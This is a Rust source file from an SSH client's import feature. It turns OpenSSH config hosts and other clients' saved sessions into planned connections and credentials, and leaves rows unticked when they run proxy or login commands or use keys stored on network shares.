//! Import connections from an OpenSSH client config (`~/.ssh/config`), or the
//! saved sessions of another client (see `sources`: MobaXterm, mRemoteNG,
//! PuTTY and the rest). A source only turns its file into candidates; the plan
//! below, its dedupe, credentials and checks are the same for every source.
//!
//! Two commands with one plan between them. `import_ssh_config_preview`
//! reads the file and reports what would be created and what is skipped,
//! writing nothing. `import_ssh_config_apply` reads the file again, builds
//! the same plan under the data lock and stores the items the user picked.
//! The items travel as hashes of their contents, so the frontend cannot ask
//! for anything the backend did not plan, and a config edited after the
//! preview is refused instead of importing what the user never saw.
//!
//! The rules for mapping a host (see also `docs/import.md`):
//!
//! - Each literal name on a `Host` line is one connection, named after it.
//!   Of two aliases that end up at the same place, the later one starts
//!   unticked: the user chooses, and neither reserves anything for the other.
//! - No `User`: the login name, which is what `ssh` itself uses.
//! - No `IdentityFile`: an agent credential, the nearest thing to what `ssh`
//!   tries first. Several `IdentityFile`s: the first, because a credential
//!   holds one key. Either way the preview says so.
//! - A key is stored as a path. Its file is never opened here.
//! - A host that cannot be imported faithfully is skipped with its reason;
//!   importing it without its port, proxy or jump host would connect to
//!   something the config does not describe.
//! - A config with a part left out that could change any host (`Match`, an
//!   `Include` that could not be read) cannot promise that of any row, so every
//!   row says so and starts unticked. The user decides, not the default.
//! - So does a row that runs a `ProxyCommand` or listens where other machines
//!   can reach it: a config copied from elsewhere must not do either by default.

use std::collections::{HashMap, HashSet};
use std::net::{IpAddr, Ipv4Addr};
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::{json, Value as Json};
use uuid::Uuid;

use crate::commands::connections::{
    check_connection, insert_new_connection, ConnectionAdvanced, ConnectionFields, MAX_NAME_CHARS,
};
use crate::commands::credentials::validate_credential_fields;
use crate::forwards::listen_addr;
use crate::models::CredentialSecrets;
use crate::models::{AppData, Connection, ConnectionKind, Credential, CredentialKind};
use crate::ssh_config::{
    display_path, expand_host_name, expand_tilde, expand_tokens, is_unix_socket, jump_value,
    parse_forward_end, parse_jump_hop, parse_port, uses_expansion, valid_host, HostEntry,
    ParsedConfig, Proxy, ResolvedHost, Source, Value, MAX_FORWARDS_PER_HOST,
};
use crate::storage::{keychain, load_data, with_data_mut_undoable};

pub(crate) mod session;
pub(crate) mod sources;

use session::{plan_session, Session, SessionFile};

#[cfg(test)]
use ts_rs::TS;

pub(crate) const DEFAULT_CONFIG_PATH: &str = "~/.ssh/config";
pub(crate) const DEFAULT_SSH_PORT: u16 = 22;
/// Hosts one import plans.
pub(crate) const MAX_HOSTS: usize = 2000;
/// What planning may spend on working out hosts, in
/// `ParsedConfig::resolve_steps`. Each host walks the whole file and apply
/// plans while holding the data lock, so hosts times file size must stay
/// bounded, not just each on its own. 2000 hosts of a dozen lines each fit.
pub(crate) const MAX_RESOLVE_STEPS: usize = 50_000_000;
/// Connections one import offers, however many forwards its hosts have.
pub(crate) const MAX_ROWS: usize = 2000;
/// Skipped entries one preview lists. A generated file can hold 100k patterns.
pub(crate) const MAX_SKIPS: usize = 2000;
/// `check_connection`'s limit, tested first so an absurdly long name is not
/// matched against every pattern in the file.
pub(crate) const UNAPPLIED_NOTE: &str = "Part of this config was not applied (see Passed over), so this may not be what ssh does for this host. Check it before ticking it";
pub(crate) const PROXY_COMMAND_NOTE: &str =
    "This command runs on your computer every time you connect, so this row starts unticked. Read it before ticking it";
pub(crate) const LOGIN_COMMAND_NOTE: &str =
    "This command runs on the host every time you sign in, so this row starts unticked. Read it before ticking it";
/// What a key on a network share does, true on every platform: said by an import
/// and by Git Sync.
macro_rules! network_key_risk {
    () => {
        "The key is on a network share: on Windows, opening it signs in to that computer and sends your login hash, every time you connect"
    };
}
pub(crate) const NETWORK_KEY_RISK: &str = concat!(network_key_risk!(), ".");
pub(crate) const NETWORK_KEY_NOTE: &str = concat!(
    network_key_risk!(),
    ", so this row starts unticked. Check it before ticking it"
);
/// Whether Windows may reach the network to read `path`: two separators first,
/// of either kind (`\\host\share`, `//host`, `\/host`, `/\host`), which also
/// covers the device forms `\\?\UNC\…` and `\\.\…` (a local `\\?\C:\…` too:
/// it only starts unticked), and the NT object prefix `\??\` with either
/// separator (`\??\UNC\…`). Every import source's keys pass here.
pub(crate) fn on_network(path: &str) -> bool {
    let c: Vec<char> = path.chars().take(4).collect();
    let sep = |i: usize| matches!(c.get(i), Some('/' | '\\'));
    // Or the NT object prefix `\??\`, which reaches `\??\UNC\host` as well.
    (sep(0) && sep(1)) || (sep(0) && c.get(1..3) == Some(&['?', '?'][..]) && sep(3))
}

pub(crate) const STALE_PREVIEW: &str =
    "The config or your connections changed since this preview. Review it again before importing.";

/// The program whose saved sessions an import reads.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
#[serde(rename_all = "snake_case")]
pub enum ImportSource {
    #[default]
    SshConfig,
    Mobaxterm,
    Mremoteng,
    Putty,
    Kitty,
    Winscp,
    Securecrt,
    Remmina,
    Tabby,
    Xshell,
}

/// Why an entry of the config is not offered for import.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
#[serde(rename_all = "snake_case")]
pub enum ImportSkipCategory {
    /// A wildcard or negated `Host` pattern, which only supplies options.
    Pattern,
    /// SSIX already has this destination.
    AlreadyImported,
    /// SSIX has a different connection under this name. It is never changed.
    NameClash,
    /// An earlier entry of this config has the same name. (One with the same
    /// destination is still offered, unticked.)
    Duplicate,
    /// Valid for `ssh`, but SSIX has no way to do it.
    Unsupported,
    /// The config's value could not be used.
    Invalid,
}

/// A credential one planned connection will use.
#[derive(Debug, Clone, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct ImportCredentialPlan {
    /// What it signs in to, in the words the connection form uses.
    pub role: String,
    pub name: String,
    pub username: String,
    /// The key's path; `null` means keys from the SSH agent, or a password.
    pub private_key_path: Option<String>,
    /// A password from the file, saved for this connection only.
    pub password: bool,
    /// Whether the credential exists already and will be shared.
    pub exists: bool,
}

/// A connection the import can create.
#[derive(Debug, Clone, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct ImportItem {
    /// Hash of what this item would create; `import_ssh_config_apply` takes it.
    pub key: String,
    pub name: String,
    /// The connection kind (`direct`, `jump_shell`, `port_forward`, ...).
    #[cfg_attr(
        test,
        ts(
            type = "\"direct\" | \"port_forward\" | \"jump_shell\" | \"remote_forward\" | \"dynamic_forward\""
        )
    )]
    #[serde(rename = "type")]
    #[cfg_attr(test, ts(rename = "type"))]
    pub kind: String,
    /// Where it goes, in one line.
    pub target: String,
    pub credentials: Vec<ImportCredentialPlan>,
    /// Shown in full: importing it means this command runs on connect.
    pub proxy_command: Option<String>,
    /// Shown in full: importing it means this command runs on the host at each sign-in.
    pub login_command: Option<String>,
    /// Defaults the import chose and details it had to drop.
    pub notes: Vec<String>,
    pub source: String,
    /// Whether the row starts ticked.
    pub preselected: bool,
}

/// An entry of the config that will not become a connection.
#[derive(Debug, Clone, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct ImportSkip {
    pub name: String,
    pub category: ImportSkipCategory,
    pub reason: String,
    pub source: String,
}

/// A line or file the reader passed over.
#[derive(Debug, Clone, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct ImportNotice {
    pub message: String,
    pub source: String,
}

#[derive(Debug, Clone, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct ImportPreview {
    pub path: String,
    /// Every file read, the config first.
    pub files: Vec<String>,
    pub items: Vec<ImportItem>,
    pub skipped: Vec<ImportSkip>,
    pub notices: Vec<ImportNotice>,
    /// Whether the file holds passwords SSIX can import (mRemoteNG with its
    /// default key): the panel then offers to.
    pub password_import: bool,
}

/// What an import stored, by name.
#[derive(Debug, Clone, Default, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct ImportResult {
    pub connections: Vec<String>,
    pub credentials: Vec<String>,
}

#[derive(Debug, Default, Deserialize)]
pub struct ImportApplyInput {
    /// The file the preview read; absent means `~/.ssh/config`.
    #[serde(default)]
    pub path: Option<String>,
    #[serde(default)]
    pub source: ImportSource,
    /// Whether the preview was asked to import passwords.
    #[serde(default)]
    pub import_passwords: bool,
    /// `ImportItem::key` of every item to create.
    pub keys: Vec<String>,
}

/// What the mapping needs from the machine it runs on.
#[derive(Clone)]
pub(crate) struct ImportEnv {
    pub(crate) home: PathBuf,
    /// What `ssh` uses when the config sets no `User`.
    local_user: Option<String>,
    /// The file connecting reads, `~/.ssh/config` (`ssh_config::host_name_of`).
    live_config: PathBuf,
    /// Whether the file imported is `live_config`: hosts are then stored by
    /// alias, so that `HostName` is applied once, when connecting, as `ssh`
    /// does. Another file's names have to be stored as it expands them.
    store_alias: bool,
}

impl ImportEnv {
    pub(crate) fn current() -> Result<Self, String> {
        let home =
            dirs::home_dir().ok_or_else(|| "Could not resolve your home directory".to_string())?;
        let local_user = ["USER", "USERNAME"]
            .iter()
            .filter_map(|name| std::env::var(name).ok())
            .map(|value| value.trim().to_string())
            .find(|value| !value.is_empty());
        Ok(Self {
            live_config: home.join(".ssh").join("config"),
            home,
            local_user,
            store_alias: false,
        })
    }

    /// This environment for importing the file at `path`.
    fn for_file(&self, path: &Path) -> Self {
        // A symlink or a `..` still names the file connecting reads.
        let same = match (path.canonicalize(), self.live_config.canonicalize()) {
            (Ok(a), Ok(b)) => a == b,
            _ => path == self.live_config,
        };
        Self {
            store_alias: same,
            ..self.clone()
        }
    }
}

/// The file to read: `~/.ssh/config` unless the user named another one.
pub(crate) fn config_path(path: Option<&str>, home: &Path) -> Result<PathBuf, String> {
    let path = path
        .map(str::trim)
        .filter(|p| !p.is_empty())
        .unwrap_or(DEFAULT_CONFIG_PATH);
    match expand_tilde(path, home) {
        Some(expanded) if path != "~" && expanded.is_absolute() => Ok(expanded),
        _ => Err("Enter an absolute path, or one that starts with ~/".to_string()),
    }
}

/// A reason a host or forward is left out.
pub(crate) struct Refusal {
    category: ImportSkipCategory,
    reason: String,
}

impl Refusal {
    pub(crate) fn invalid(reason: impl Into<String>) -> Self {
        Self {
            category: ImportSkipCategory::Invalid,
            reason: reason.into(),
        }
    }

    pub(crate) fn unsupported(reason: impl Into<String>) -> Self {
        Self {
            category: ImportSkipCategory::Unsupported,
            reason: reason.into(),
        }
    }

    pub(crate) fn category(&self) -> ImportSkipCategory {
        self.category
    }

    pub(crate) fn skip(self, name: &str, source: &Source) -> ImportSkip {
        ImportSkip {
            name: shown_text(name),
            category: self.category,
            reason: shown_text(&self.reason),
            source: source.to_string(),
        }
    }
}

/// `text` from a file as a skip row shows it: without control characters or
/// invisible formatting (a right-to-left override), which could make the row
/// read as something else.
pub(crate) fn shown_text(text: &str) -> String {
    text.chars()
        .filter(|&c| !c.is_control() && !crate::ssh::auth_prompt::is_invisible_formatting(c))
        .collect()
}

/// Whether a name from a file holds what would hide what the row is: a line
/// break, an escape or a direction override. Direction marks alone (U+200E,
/// U+200F, U+061C) are kept: real Hebrew and Arabic names hold them, and they
/// reorder nothing around them.
pub(crate) fn hides_text(text: &str) -> bool {
    text.chars().any(|c| {
        c.is_control()
            || matches!(c, '\u{2028}' | '\u{2029}')
            || matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')
    })
}

/// The credential a host needs, before it is known whether one exists.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize)]
pub(crate) struct CredentialSpec {
    pub(crate) username: String,
    /// `None` means keys from the SSH agent, unless there is a password.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub(crate) key_path: Option<String>,
    /// A password from the file. Serialized only as `by_hand`, which is how a
    /// stored password credential answers (`connection_signature`), so the
    /// password itself never reaches a row's key.
    #[serde(
        rename = "by_hand",
        skip_serializing_if = "Option::is_none",
        serialize_with = "present"
    )]
    pub(crate) password: Option<String>,
}

fn present<S: serde::Serializer>(_: &Option<String>, serializer: S) -> Result<S::Ok, S::Error> {
    serializer.serialize_bool(true)
}

impl CredentialSpec {
    fn default_name(&self) -> String {
        let name = match &self.key_path {
            Some(path) => {
                let file = Path::new(path)
                    .file_name()
                    .map(|f| f.to_string_lossy().into_owned())
                    .unwrap_or_else(|| path.clone());
                format!("{}@{}", self.username, file)
            }
            None => format!("{} (agent)", self.username),
        };
        // Room for the " (2)" `CredentialBook::free_name` may add.
        name.chars().take(MAX_NAME_CHARS - 8).collect()
    }

    fn kind(&self) -> CredentialKind {
        if self.password.is_some() {
            // The password itself goes to the secrets store (`CredentialBook::store`).
            return CredentialKind::Password {
                password: String::new(),
            };
        }
        match &self.key_path {
            Some(path) => CredentialKind::SshKey {
                private_key_path: Some(path.clone()),
                private_key: None,
                passphrase: None,
            },
            None => CredentialKind::any_agent_key(),
        }
    }

    /// What a stored credential says, in the terms a config can say it. `None`
    /// for a password, an inline key or one pinned agent key, which a config
    /// never describes here. A key path typed with `~` is read from `home`, as
    /// connecting reads it.
    fn of_stored(credential: &Credential, home: &Path) -> Option<Self> {
        let key_path = match &credential.kind {
            CredentialKind::SshKey {
                private_key_path: Some(path),
                ..
            } => Some(
                expand_tilde(path, home)
                    .map_or_else(|| path.clone(), |p| p.to_string_lossy().into_owned()),
            ),
            CredentialKind::Agent {
                key_fingerprint: None,
                ..
            } => None,
            _ => return None,
        };
        Some(Self {
            username: credential.username.clone(),
            key_path,
            password: None,
        })
    }
}

/// The credentials a plan can share and the names it cannot take, indexed
/// because a config can hold thousands of hosts with one key's file name.
#[derive(Default)]
pub(crate) struct CredentialBook {
    /// What each named credential says, to its id and name. Private ones
    /// belong to their connection and are never shared.
    shareable: HashMap<CredentialSpec, (String, String)>,
    taken: HashSet<String>,
    /// Per base name, the number to try next.
    next_number: HashMap<String, usize>,
    /// Passwords of the credentials `store` made, by credential id: written
    /// to the secrets store in one go once every row is stored.
    passwords: Vec<(String, CredentialSecrets)>,
}

impl CredentialBook {
    fn of(credentials: &[Credential], home: &Path) -> Self {
        let mut book = Self::default();
        for credential in credentials {
            book.taken.insert(credential.name.clone());
            if credential.is_private {
                continue;
            }
            if let Some(spec) = CredentialSpec::of_stored(credential, home) {
                book.shareable
                    .entry(spec)
                    .or_insert_with(|| (credential.id.clone(), credential.name.clone()));
            }
        }
        book
    }

    fn free_name(&self, base: &str) -> String {
        if !self.taken.contains(base) {
            return base.to_string();
        }
        let first = self.next_number.get(base).copied().unwrap_or(2);
        (first..)
            .map(|n| format!("{base} ({n})"))
            .find(|name| !self.taken.contains(name))
            .unwrap_or_else(|| base.to_string())
    }

    /// The name `spec` goes by, given what is in the book so far.
    fn name_for(&self, spec: &CredentialSpec) -> String {
        if spec.password.is_some() {
            return "This connection's password".to_string();
        }
        match self.shareable.get(spec) {
            Some((_, name)) => name.clone(),
            None => self.free_name(&spec.default_name()),
        }
    }

    /// The credential `spec` needs, unless a shareable one exists. Only a path
    /// and a username go in: there is nothing for the secrets file.
    fn draft(&self, spec: &CredentialSpec) -> Result<Credential, String> {
        // A password belongs to its connection, as the form's inline one does.
        let is_private = spec.password.is_some();
        let name = if is_private {
            format!("inline-{}", Uuid::new_v4())
        } else {
            self.name_for(spec)
        };
        validate_credential_fields(&name, &spec.username, is_private)?;
        Ok(Credential {
            id: Uuid::new_v4().to_string(),
            name,
            username: spec.username.clone(),
            kind: spec.kind(),
            is_private,
        })
    }

    /// Find the credential `spec` describes, or store it in `data` and enter
    /// it here, so it takes its name and the next host can share it.
    fn store(&mut self, data: &mut AppData, spec: &CredentialSpec) -> Result<String, String> {
        if let Some((id, _)) = self.shareable.get(spec) {
            return Ok(id.clone());
        }
        let credential = self.draft(spec)?;
        if let Some(password) = &spec.password {
            let secrets = CredentialSecrets {
                password: Some(password.clone()),
                ..CredentialSecrets::default()
            };
            self.passwords.push((credential.id.clone(), secrets));
            let id = credential.id.clone();
            data.credentials.push(credential);
            return Ok(id);
        }
        let base = spec.default_name();
        if credential.name != base {
            *self.next_number.entry(base).or_insert(2) += 1;
        }
        let id = credential.id.clone();
        self.taken.insert(credential.name.clone());
        self.shareable
            .insert(spec.clone(), (id.clone(), credential.name.clone()));
        data.credentials.push(credential);
        Ok(id)
    }
}

/// One SSH server as the config describes it: a host, or a jump host.
#[derive(Debug, Clone)]
pub(crate) struct ServerPlan {
    /// What the connection stores: see [`ImportEnv::store_alias`].
    pub(crate) host: String,
    /// The `HostName` it stands for, as `ssh` would use it.
    pub(crate) host_name: String,
    pub(crate) port: u16,
    pub(crate) credential: CredentialSpec,
    /// `HostKeyAlias`: the name its host key is recorded under.
    pub(crate) host_key_alias: Option<String>,
    pub(crate) notes: Vec<String>,
}

impl ServerPlan {
    fn address(&self) -> String {
        format!(
            "{}@{}:{}",
            self.credential.username, self.host_name, self.port
        )
    }
}

/// What an `IdentityFile` path may refer to.
pub(crate) struct IdentityTokens<'a> {
    env: &'a ImportEnv,
    alias: &'a str,
    host: &'a str,
    port: u16,
    user: &'a str,
}

/// Turn an `IdentityFile` value into the absolute path a credential stores,
/// which is opened as written when connecting. Nothing reads the file here.
pub(crate) fn identity_path(raw: &str, tokens: &IdentityTokens) -> Result<String, String> {
    if raw.contains("${") {
        return Err(format!(
            "IdentityFile '{raw}' uses an environment variable, which SSIX cannot expand"
        ));
    }
    let expanded = expand_tokens(raw, |token| match token {
        Some('d') => Ok(tokens.env.home.to_string_lossy().into_owned()),
        Some('h') => Ok(tokens.host.to_string()),
        Some('n') => Ok(tokens.alias.to_string()),
        Some('p') => Ok(tokens.port.to_string()),
        Some('r') => Ok(tokens.user.to_string()),
        Some('u') if tokens.env.local_user.is_some() => {
            Ok(tokens.env.local_user.clone().unwrap_or_default())
        }
        Some(other) => Err(format!(
            "IdentityFile '{raw}' uses the token %{other}, which SSIX cannot expand"
        )),
        None => Err(format!("IdentityFile '{raw}' ends with a lone %")),
    })?;
    let path = expand_tilde(&expanded, &tokens.env.home).ok_or_else(|| {
        format!("IdentityFile '{raw}' uses a ~user path, which SSIX cannot expand")
    })?;
    if !path.is_absolute() {
        return Err(format!(
            "IdentityFile '{raw}' is a relative path, so it depends on where ssh runs"
        ));
    }
    Ok(path.to_string_lossy().into_owned())
}

/// Work out one server from its resolved options. `user` and `port` are the
/// explicit parts of a `ProxyJump` hop, which win over the hop's own config.
pub(crate) fn server_plan(
    env: &ImportEnv,
    alias: &str,
    resolved: &ResolvedHost,
    user: Option<&str>,
    port: Option<u16>,
) -> Result<ServerPlan, Refusal> {
    let mut notes = Vec::new();

    let host = match &resolved.host_name {
        Some(value) => {
            let raw = value.single().map_err(Refusal::invalid)?;
            expand_host_name(raw, alias)
                .map_err(|why| Refusal::unsupported(format!("{why} (on {})", value.at)))?
        }
        None => alias.to_string(),
    };
    if !valid_host(&host) {
        return Err(Refusal::invalid(format!("'{host}' cannot be a host name")));
    }
    // A stored alias is looked up again at connect, where saving has trimmed
    // it: `" web"` would match no block and dial the name `web`.
    if env.store_alias && !valid_host(alias) {
        return Err(Refusal::invalid(format!(
            "'{alias}' cannot be stored as a host alias"
        )));
    }

    let port = match (port, &resolved.port) {
        (Some(port), _) => port,
        (None, Some(value)) => {
            let raw = value.single().map_err(Refusal::invalid)?;
            parse_port(raw)
                .map_err(|why| Refusal::invalid(format!("Port on {}: {why}", value.at)))?
        }
        (None, None) => DEFAULT_SSH_PORT,
    };

    let username = match (user, &resolved.user) {
        (Some(user), _) => {
            if uses_expansion(user) {
                return Err(Refusal::unsupported(format!(
                    "The user '{user}' in ProxyJump uses a token or environment variable, which SSIX cannot expand"
                )));
            }
            user.to_string()
        }
        (None, Some(value)) => {
            let raw = value.single().map_err(Refusal::invalid)?;
            if uses_expansion(raw) {
                return Err(Refusal::unsupported(format!(
                    "User on {} uses a token or environment variable, which SSIX cannot expand",
                    value.at
                )));
            }
            raw.to_string()
        }
        (None, None) => match &env.local_user {
            Some(local) => {
                notes.push(format!(
                    "The config sets no User: signs in as {local}, your login name, as ssh does"
                ));
                local.clone()
            }
            None => {
                return Err(Refusal::unsupported(
                    "The config sets no User and your login name could not be determined",
                ))
            }
        },
    };

    let host_key_alias = match &resolved.host_key_alias {
        Some(value) => {
            let alias = value.single().map_err(Refusal::invalid)?;
            if !valid_host(alias) {
                return Err(Refusal::invalid(format!(
                    "HostKeyAlias on {}: '{alias}' cannot be a host name",
                    value.at
                )));
            }
            Some(alias.to_string())
        }
        None => None,
    };

    let identities: Vec<&Value> = resolved
        .identity_files
        .iter()
        .filter(|value| !matches!(value.single(), Ok(word) if word.eq_ignore_ascii_case("none")))
        .collect();
    let key_path = match identities.first() {
        Some(value) => {
            let raw = value.single().map_err(Refusal::invalid)?;
            let tokens = IdentityTokens {
                env,
                alias,
                host: &host,
                port,
                user: &username,
            };
            Some(identity_path(raw, &tokens).map_err(Refusal::unsupported)?)
        }
        None => {
            notes.push("The config sets no IdentityFile: signs in with the SSH agent".to_string());
            None
        }
    };
    if identities.len() > 1 {
        notes.push(format!(
            "The config lists {} identity files: SSIX uses the first",
            identities.len()
        ));
    }

    Ok(ServerPlan {
        host: if env.store_alias {
            alias.to_string()
        } else {
            host.clone()
        },
        host_name: host,
        port,
        credential: CredentialSpec {
            username,
            key_path,
            password: None,
        },
        host_key_alias,
        notes,
    })
}

/// How a host is reached.
pub(crate) enum Route {
    Direct,
    Command(String),
    Jump(ServerPlan),
}

pub(crate) fn proxy_is_none(proxy: &Proxy) -> bool {
    match proxy {
        // Raw, as `apply` reads it: to `ssh`, `none # why` is a host called none.
        Proxy::Jump(value) => value.raw.eq_ignore_ascii_case("none"),
        Proxy::Command(value) => value.raw.trim().eq_ignore_ascii_case("none"),
    }
}

pub(crate) fn route(
    env: &ImportEnv,
    config: &ParsedConfig,
    alias: &str,
    resolved: &ResolvedHost,
    server: &ServerPlan,
) -> Result<Route, Refusal> {
    let Some(proxy) = &resolved.proxy else {
        return Ok(Route::Direct);
    };
    if proxy_is_none(proxy) {
        return Ok(Route::Direct);
    }
    match proxy {
        Proxy::Command(value) => {
            value.args.as_ref().map_err(Refusal::invalid)?;
            let command = value.raw.trim();
            // With the real values: connecting expands it the same way, and
            // refuses a host or user that is not safe in a command line.
            crate::ssh::proxy::expand(
                command,
                &server.host_name,
                server.port,
                &server.credential.username,
            )
            .map_err(|why| Refusal::unsupported(format!("{why} (on {})", value.at)))?;
            Ok(Route::Command(command.to_string()))
        }
        Proxy::Jump(value) => {
            value.args.as_ref().map_err(Refusal::invalid)?;
            let text = jump_value(&value.raw);
            let hops = text.split(',').count();
            if hops > 1 {
                return Err(Refusal::unsupported(format!(
                    "ProxyJump on {} has {hops} hops ({text}): SSIX connects through one jump host",
                    value.at
                )));
            }
            let hop = parse_jump_hop(text)
                .map_err(|why| Refusal::invalid(format!("ProxyJump on {}: {why}", value.at)))?;
            if hop.host == alias {
                return Err(Refusal::unsupported(format!(
                    "ProxyJump on {} makes this host jump through itself",
                    value.at
                )));
            }
            let resolved_hop = config.resolve(&hop.host);
            if resolved_hop
                .proxy
                .as_ref()
                .is_some_and(|p| !proxy_is_none(p))
            {
                return Err(Refusal::unsupported(format!(
                    "The jump host {} goes through another hop of its own: SSIX connects through one jump host",
                    hop.host
                )));
            }
            let server = server_plan(env, &hop.host, &resolved_hop, hop.user.as_deref(), hop.port)
                .map_err(|refusal| Refusal {
                    category: refusal.category,
                    reason: format!("Jump host {}: {}", hop.host, refusal.reason),
                })?;
            let mut server = server;
            if let Some(alias) = server.host_key_alias.take() {
                server.notes.push(format!(
                    "Its HostKeyAlias {alias} is not used: SSIX records a jump host's key under its host and port"
                ));
            }
            Ok(Route::Jump(server))
        }
    }
}

/// A connection the config asks for, with its credentials still described
/// rather than resolved.
#[derive(Debug, Clone)]
pub(crate) struct PlannedConnection {
    pub(crate) name: String,
    pub(crate) source: Source,
    host: String,
    port: u16,
    /// `gateway_credential_id` stays blank until the credential exists.
    kind: ConnectionKind,
    /// `None` on a direct connection: it asks for the login when it opens.
    pub(crate) target_credential: Option<CredentialSpec>,
    gateway_credential: Option<CredentialSpec>,
    proxy_command: Option<String>,
    /// The `HostKeyAlias` of the server it signs in to first or last: the
    /// target of a jump connection, the SSH server of a forward.
    host_key_alias: Option<String>,
    /// A forward listening where other machines may reach it.
    open_bind: bool,
    pub(crate) summary: String,
    pub(crate) notes: Vec<String>,
    /// What another client's session adds: an SSH config has none of these.
    pub(crate) folder: Option<String>,
    pub(crate) tags: Vec<String>,
    /// Run on the host after login.
    pub(crate) login_command: Option<String>,
}

impl PlannedConnection {
    /// Identifies what this item creates, so `import_ssh_config_apply` can
    /// tell the item it re-planned is the one the user saw. Credential names
    /// stay out: they follow from what else is stored at the time.
    fn key(&self) -> String {
        let contents = json!({
            "name": self.name,
            "host": self.host,
            "port": self.port,
            "kind": self.kind,
            "target": self.target_credential,
            "gateway": self.gateway_credential,
            "proxy": self.proxy_command,
            "host_key_alias": self.host_key_alias,
            "folder": self.folder,
            "tags": self.tags,
            "login_command": self.login_command,
        });
        crate::storage::backup::sha256_hex(contents.to_string().as_bytes())
    }

    fn signature(&self) -> Json {
        signature(
            &self.kind,
            self.host.as_str(),
            self.port,
            self.proxy_command.as_deref(),
            json!(self.target_credential),
            json!(self.gateway_credential),
        )
    }

    /// The credentials it signs in with, first hop first, in the words the
    /// connection form uses.
    fn credentials_by_role(&self) -> Vec<(&CredentialSpec, &'static str)> {
        let mut roles = Vec::new();
        if let Some(spec) = &self.gateway_credential {
            let role = if self.kind.is_forward() {
                "SSH server credential"
            } else {
                "Jump host credential"
            };
            roles.push((spec, role));
        }
        if let Some(spec) = &self.target_credential {
            let role = if self.gateway_credential.is_some() {
                "Target credential"
            } else {
                "Credential"
            };
            roles.push((spec, role));
        }
        roles
    }

    fn fields(&self, target_id: Option<String>, gateway_id: Option<String>) -> ConnectionFields {
        let mut kind = self.kind.clone();
        if let (Some(slot), Some(id)) = (kind.gateway_credential_id_mut(), gateway_id) {
            *slot = id;
        }
        ConnectionFields {
            name: self.name.clone(),
            host: self.host.clone(),
            port: self.port,
            credential_id: target_id,
            kind,
            verbosity: 0,
            extra_args: None,
            proxy_command: self.proxy_command.clone(),
            login_command: self.login_command.clone(),
            remote_path: None,
            tags: self.tags.clone(),
            color: None,
            advanced: ConnectionAdvanced {
                host_key_alias: self.host_key_alias.clone(),
                folder: self.folder.clone(),
                ask_login: self.target_credential.is_none()
                    && matches!(self.kind, ConnectionKind::Direct),
                ..ConnectionAdvanced::default()
            },
        }
    }
}

/// Where a connection goes and who it signs in as, whatever it is called. Two
/// hosts for one server with different keys are two accounts, as in the classic
/// `github-work` and `github-personal`. A stored connection answers with its
/// credential's key path, so one the user moved to a password no longer matches;
/// `KnownConnections` still refuses its name, which keeps it from being overwritten.
pub(crate) fn signature(
    kind: &ConnectionKind,
    host: &str,
    port: u16,
    proxy_command: Option<&str>,
    target: Json,
    gateway: Json,
) -> Json {
    let mut kind_json = serde_json::to_value(kind).unwrap_or(Json::Null);
    if let Some(fields) = kind_json.as_object_mut() {
        fields.remove("gateway_credential_id");
    }
    // Two-hop kinds repeat their far end in `host` and `port`.
    let direct = matches!(kind, ConnectionKind::Direct);
    json!({
        "kind": kind_json,
        "host": direct.then_some(host),
        "port": direct.then_some(port),
        "proxy": proxy_command.map(str::trim).filter(|p| !p.is_empty()),
        "target": target,
        "gateway": gateway,
    })
}

pub(crate) fn connection_signature(
    connection: &Connection,
    credentials: &[Credential],
    home: &Path,
) -> Json {
    let identity = |id: &str| {
        let Some(credential) = credentials.iter().find(|c| c.id == id) else {
            return Json::Null;
        };
        match CredentialSpec::of_stored(credential, home) {
            Some(spec) => json!(spec),
            None => json!({ "username": credential.username, "by_hand": true }),
        }
    };
    let gateway = connection
        .kind
        .gateway_credential_id()
        .map_or(Json::Null, identity);
    // A forward only signs in to its SSH server; its `credential_id` is unused.
    let target = if connection.kind.is_forward() {
        Json::Null
    } else {
        connection
            .credential_id
            .as_deref()
            .map_or(Json::Null, identity)
    };
    signature(
        &connection.kind,
        &connection.host,
        connection.port,
        connection.proxy_command.as_deref(),
        target,
        gateway,
    )
}

pub(crate) fn main_connection(
    alias: &str,
    at: &Source,
    server: &ServerPlan,
    route: &Route,
) -> PlannedConnection {
    let mut planned = PlannedConnection {
        name: alias.to_string(),
        source: at.clone(),
        host: server.host.clone(),
        port: server.port,
        kind: ConnectionKind::Direct,
        target_credential: Some(server.credential.clone()),
        gateway_credential: None,
        proxy_command: None,
        host_key_alias: server.host_key_alias.clone(),
        open_bind: false,
        summary: server.address(),
        notes: server.notes.clone(),
        folder: None,
        tags: Vec::new(),
        login_command: None,
    };
    match route {
        Route::Direct => {}
        Route::Command(command) => planned.proxy_command = Some(command.clone()),
        Route::Jump(jump) => {
            planned.kind = ConnectionKind::JumpShell {
                gateway_host: jump.host.clone(),
                gateway_port: jump.port,
                gateway_credential_id: String::new(),
                destination_host: server.host.clone(),
                destination_port: server.port,
            };
            planned.gateway_credential = Some(jump.credential.clone());
            planned.summary = format!("{} through {}", server.address(), jump.address());
            planned
                .notes
                .extend(jump.notes.iter().map(|note| format!("Jump host: {note}")));
        }
    }
    planned
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum ForwardFlavor {
    Local,
    Remote,
    Dynamic,
}

